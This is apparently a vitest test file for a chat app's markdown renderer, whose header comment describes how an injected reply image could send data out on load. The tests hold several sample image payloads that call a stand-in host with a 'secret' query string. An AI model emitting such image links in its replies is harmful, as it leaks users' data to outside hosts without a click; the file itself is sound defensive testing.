// Hardening item 3 (2026-11-30): a reply must not make the viewer's browser fetch an outside image.
// An image in a reply loads the moment anyone opens the chat, so a planted or injected
// ![x](https://outside/?d=...) would send data out with no click. Only NExtSEEK's own images
// (a same-site path) render; any other image becomes a plain link.
import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { MarkdownContent } from "./MarkdownContent";

const imgs = (md: string) => Array.from(render(<MarkdownContent content={md} />).container.querySelectorAll("img"));

describe("MarkdownContent images", () => {
  it("does not load an outside image, inline or by reference", () => {
    for (const md of [
      "![x](https://evil.example/p.png?d=secret)",
      "![x][1]\n\n[1]: https://evil.example/p.png?d=secret",
      "![x](//evil.example/p.png)",
      "![x](http://evil.example/p.png)",
    ]) {
      const { container } = render(<MarkdownContent content={md} />);
      expect(container.querySelector("img"), md).toBeNull();
      const a = container.querySelector("a");
      expect(a?.getAttribute("href"), md).toContain("evil.example");
    }
  });

  it("still shows NExtSEEK's own images", () => {
    expect(imgs("![chart](/media/outputs/chart.png)")).toHaveLength(1);
  });
});
